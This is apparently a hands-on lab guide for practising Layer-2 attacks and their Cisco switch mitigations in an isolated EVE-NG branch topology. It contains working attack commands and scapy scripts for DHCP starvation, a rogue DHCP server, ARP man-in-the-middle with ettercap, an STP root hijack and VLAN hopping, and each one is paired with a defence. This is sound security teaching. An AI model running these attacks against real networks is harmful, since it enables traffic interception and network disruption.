# Lab A1 — L2 Attack Matrix: Server-VLAN Branch

| | |
|---|---|
| Track | 05 · Attacks |
| RAM | ~5.5 GB (2× IOSvL2 + IOSv + 3× Ubuntu/Kali) |
| Prereqs | Lab S2 recommended (same toolchain and mitigations) |
| Attacker | Kali — **local/insider** (plugged into the switch) |

## Devices

| Device | EVE-NG template | RAM | Notes |
|---|---|---|---|
| R-EDGE | Cisco IOSv | 512 MB | gateway + DHCP |
| SW1, SW2 | Cisco IOSvL2 | 768 MB | access/target switches |
| SRV, PC1 | Linux (Ubuntu) | 1024 MB | server VLAN / victim (ens3) |
| KALI | Linux (Kali) | 2048 MB | attacker (eth0) |

## Goal

Run a complete Layer-2 attack campaign against a branch that **also hosts a server VLAN**: recon, rogue DHCP + DHCP starvation, ARP MITM against the gateway, cross-VLAN ARP probing, STP root hijack, VLAN hopping — then harden the switch and prove every mitigation stops the attack.

## What it simulates

An insider threat or planted device in a branch office whose switch also carries servers. The story L2 security tells: flat trust is the enemy — a single hostile port can starve DHCP, steal the gateway role, hijack spanning-tree, and record everyone's traffic. You play both red and blue.

## Technologies utilized

- nmap recon across VLANs (inter-VLAN routing exposure)
- Port security, DHCP snooping + rate limiting, Dynamic ARP Inspection
- Rogue DHCP + **DHCP starvation** (yersinia)
- ARP spoofing intra-VLAN + against the gateway (ettercap), cross-VLAN ARP behavior (scapy)
- **STP root hijack** (scapy superior BPDUs) → root guard, BPDU guard, err-disable recovery
- VLAN hopping (scapy double-tag) vs native-VLAN hardening
- tcpdump/Wireshark as evidence for every phase

## Topology

```
         ┌────────────┐
         │   R-EDGE   │
         │ DHCP + GW  │
         └──────│─────┘
                │ Gi0/0 · trunk (10,20)
                │
         ┌──────┴─────┐   ┌────────────┐
         │    SW1     ├───┤    SW2     │
         │  (IOSvL2)  │   │  (IOSvL2)  │
         └──────┬─────┘   └────────────┘
                │      trunk     │
                │                │
                │ access vlan 10 │ access vlan 20
┌───────────────┴────────┐ ┌─────┴──────┐
│    VLAN 10 (access)    │ │    SRV     │
│┌─────────┐ ┌──────────┐│ │10.30.20.10 │
││PC1 · .50│ │KALI · .66││ └────────────┘
│└─────────┘ └──────────┘│
└────────────────────────┘
(SW1 Gi0/3 spare — KALI arrives in Lab S2)
```
![Editorial diagram](../../diagrams/a1-l2-attack-matrix.png) — click to open the [standalone diagram](../../diagrams/a1-l2-attack-matrix.html)


**Cabling / addressing:**

```
R-EDGE Gi0/0 ── SW1 Gi0/3    trunk dot1q 10,20 (subif .10 .20)
SW1 Gi0/0    ── SW2 Gi0/0    trunk dot1q 10,20
SW1 Gi0/1    ·· PC1 ens3     access vlan 10 (10.30.10.50/24)
SW1 Gi0/2    ·· KALI eth0    access vlan 10 (10.30.10.66/24)
SW2 Gi0/1    ·· SRV ens3     access vlan 20 (10.30.20.10/24)
Native VLAN 99 everywhere, nonegotiate — from day one
```

## Desired results

- [ ] Recon: nmap from KALI finds SRV **across** VLANs (inter-VLAN routing is on by default) — documented as finding #1
- [ ] DHCP starvation exhausts R-EDGE's pool; rogue DHCP then wins leases; snooping + rate limit stop both
- [ ] Gateway ARP MITM: PC1 resolves 10.30.10.1 to KALI's MAC; DAI kills it
- [ ] Cross-VLAN ARP spoof attempt fails — explained in notes (routers don't bridge ARP)
- [ ] Gateway-MITM visibility: with the MITM live, tcpdump on KALI sees PC1↔SRV flows — why intra-VLAN MITM still leaks cross-VLAN traffic
- [ ] STP root hijack (bpduguard off) wins root; root guard/BPDU guard block and err-disable the port
- [ ] VLAN hop attempt blocked by native-VLAN hardening
- [ ] Wireshark before/after capture for every attack

## Step-by-step procedure

### Step 1 — Build and base-configure

1. New lab `A1-L2-Matrix`. Nodes: R-EDGE (IOSv 512MB), SW1/SW2 (IOSvL2 768MB), SRV/PC1 (Linux 1GB), KALI (Linux 2GB).
2. Cable per the list above; start everything.
3. SW1/SW2 — VLANs 10/20/99, trunks (allowed 10,20), native 99, `nonegotiate`:
```
vtp mode transparent
vlan 10,20,99
interface gi0/0            ! SW1: to SW2 · SW2: to SW1
 switchport trunk encapsulation dot1q
 switchport mode trunk
 switchport trunk allowed vlan 10,20
 switchport trunk native vlan 99
 switchport nonegotiate
```
SW1 Gi0/3 → R-EDGE: same trunk settings. Access ports (SW1 Gi0/1-2, SW2 Gi0/1): `switchport mode access`, `switchport access vlan 10|20`.
4. R-EDGE — router-on-a-stick + DHCP:
```
interface gi0/0.10
 encapsulation dot1Q 10
 ip address 10.30.10.1 255.255.255.0
interface gi0/0.20
 encapsulation dot1Q 20
 ip address 10.30.20.1 255.255.255.0
interface loopback0
 ip address 10.30.99.1 255.255.255.255
ip dhcp excluded-address 10.30.10.1 10.30.10.9
ip dhcp pool V10
 network 10.30.10.0 255.255.255.0
 default-router 10.30.10.1
 dns-server 1.1.1.1
```
5. Hosts: SRV `10.30.20.10/24` gw `10.30.20.1`, install nginx+ssh (attach SRV's second NIC to **Cloud pnet0** for `sudo apt install -y nginx openssh-server`, then remove); PC1 `10.30.10.50/24`; KALI `10.30.10.66/24` (static via `ip addr add`).
✅ Checkpoint: PC1 → `ping 10.30.20.10` works (inter-VLAN); DHCP lease from R-EDGE.

### Step 2 — Recon (document the flat-trust problem)

```bash
# KALI
nmap -sn 10.30.10.0/24          # who's on my VLAN
nmap -sV -p 22,80,443 10.30.20.10   # servers, ACROSS the VLAN via routing
```
✅ SRV's services visible from a user port. Note it as finding #1 (no segmentation policy between user and server VLANs).

### Step 3 — Rogue DHCP + DHCP starvation → snooping + rate limit

1. Starve the pool from KALI: `sudo yersinia -I` → `[d]hcp` → attack **1** (DISCOVER flood). Watch `show ip dhcp binding` on R-EDGE fill with bogus leases.
2. Rogue server (as in Lab S2): `isc-dhcp-server` on KALI with pool `10.30.10.100-200`, router `10.30.10.66` → PC1 renews and gets Kali's gateway.
3. Mitigate on SW1+SW2:
```
ip dhcp snooping
ip dhcp snooping vlan 10,20
interface gi0/0                 ! uplinks: trust
 ip dhcp snooping trust
interface range gi0/1 - 2       ! access: untrusted + rate limit
 ip dhcp snooping limit rate 10
```
(SW1 Gi0/3 to R-EDGE also `trust` — it carries the real DHCP server.)
4. Re-run starvation + rogue server.
✅ Pool recovers after `clear ip dhcp binding *`; PC1 leases from R-EDGE only.

### Step 4 — Gateway ARP MITM → DAI

1. KALI: `sudo ettercap -T -i eth0 -M arp:remote /10.30.10.1// /10.30.10.50//`
2. PC1: `ip neigh` → 10.30.10.1 = **KALI's MAC**. KALI `sudo tcpdump -i eth0 -n` shows PC1's flows — including PC1→10.30.20.10 (cross-VLAN traffic transits the gateway, so you see it all).
3. Mitigate (SW1+SW2, snooping already on):
```
ip arp inspection vlan 10,20
interface gi0/0
 ip arp inspection trust
interface gi0/3
 ip arp inspection trust
```
4. Re-attack.
✅ `show ip arp inspection statistics` counts drops; PC1's gateway MAC stays honest.

### Step 5 — Cross-VLAN ARP probe (teaching moment)

```python
# KALI — scapy: try to poison SRV's ARP from VLAN 10
from scapy.all import send
send(ARP(op=2, pdst="10.30.20.10", psrc="10.30.20.1",
         hwdst="ff:ff:ff:ff:ff:ff"))
```
✅ Nothing happens — ARP is L2 and dies at R-EDGE. Write the takeaway: **L2 attacks don't cross routers; they don't have to — the gateway MITM from Step 4 already sees everything.**

### Step 6 — STP root hijack → root guard / BPDU guard

1. Temporarily disable BPDU guard on the attacker port (SW1):
```
interface gi0/2
 no spanning-tree bpduguard enable
```
2. KALI — flood superior BPDUs (priority 0):
```python
from scapy.all import sendp, Dot3, LLC, STP
sendp(Dot3(dst="01:00:0c:cc:cc:cc")/
      LLC(dsap=0x42, ssap=0x42, ctrl=3)/
      STP(bpid=0, rootid=0, rootmac="00:11:22:33:44:55",
          bridgeid=0, bridgemac="00:11:22:33:44:55"),
      iface="eth0", loop=1, inter=2)
```
3. Watch SW1/SW2: `show spanning-tree` → root becomes 00:11:22:33:44:55; PC1's ping to SRV stutters (topology churn).
4. Defend (SW1+SW2 — on all access ports AND SW1 Gi0/3 facing R-EDGE):
```
interface range gi0/1 - 3
 spanning-tree guard root
interface gi0/2
 spanning-tree bpduguard enable
```
5. Re-attack → port goes **err-disable**. Recover: `shutdown`/`no shutdown` (or `errdisable recovery cause bpduguard`).

✅ Root returns to the switch; attacker port blocked.

### Step 7 — VLAN hop attempt

```python
# KALI — scapy: outer = native (99), inner = target (20)
from scapy.all import send
send(Dot1Q(vlan=99)/Dot1Q(vlan=20)/IP(dst="10.30.20.10")/ICMP())
```
✅ Blocked — native VLAN hardening (from Step 1) means the outer tag never gets stripped into a useful VLAN. Capture the failed frame for evidence.

### Step 8 — Full re-test

Run all four attacks against the fully hardened switch (snooping, DAI, root guard, bpduguard, native hardening, port-security `maximum 2 sticky` on access ports) — every one must fail.

## Break/fix drills

- Move KALI's port into **VLAN 20** → rogue DHCP now attacks the server VLAN; why server VLANs need snooping too
- Remove root guard AND bpduguard → persistent root churn; find it via `show spanning-tree` inconsistent ports
- Set `ip dhcp snooping trust` on an access port → rogue DHCP passes again

## Stretch goals

- Rogue **DHCPv6/RA** and RA guard concepts
- 802.1X with FreeRADIUS (MAB for the printer port)
- Storm control + `errdisable recovery` timers
- BPDU filter pitfalls (why it's NOT the same as bpdu guard)

## Evidence to keep

`captures/` (per attack, before/after mitigation) · `configs/` (hardened SW1/SW2) · `notes.md` (attack → symptom → mitigation → proof table + the cross-VLAN ARP finding)
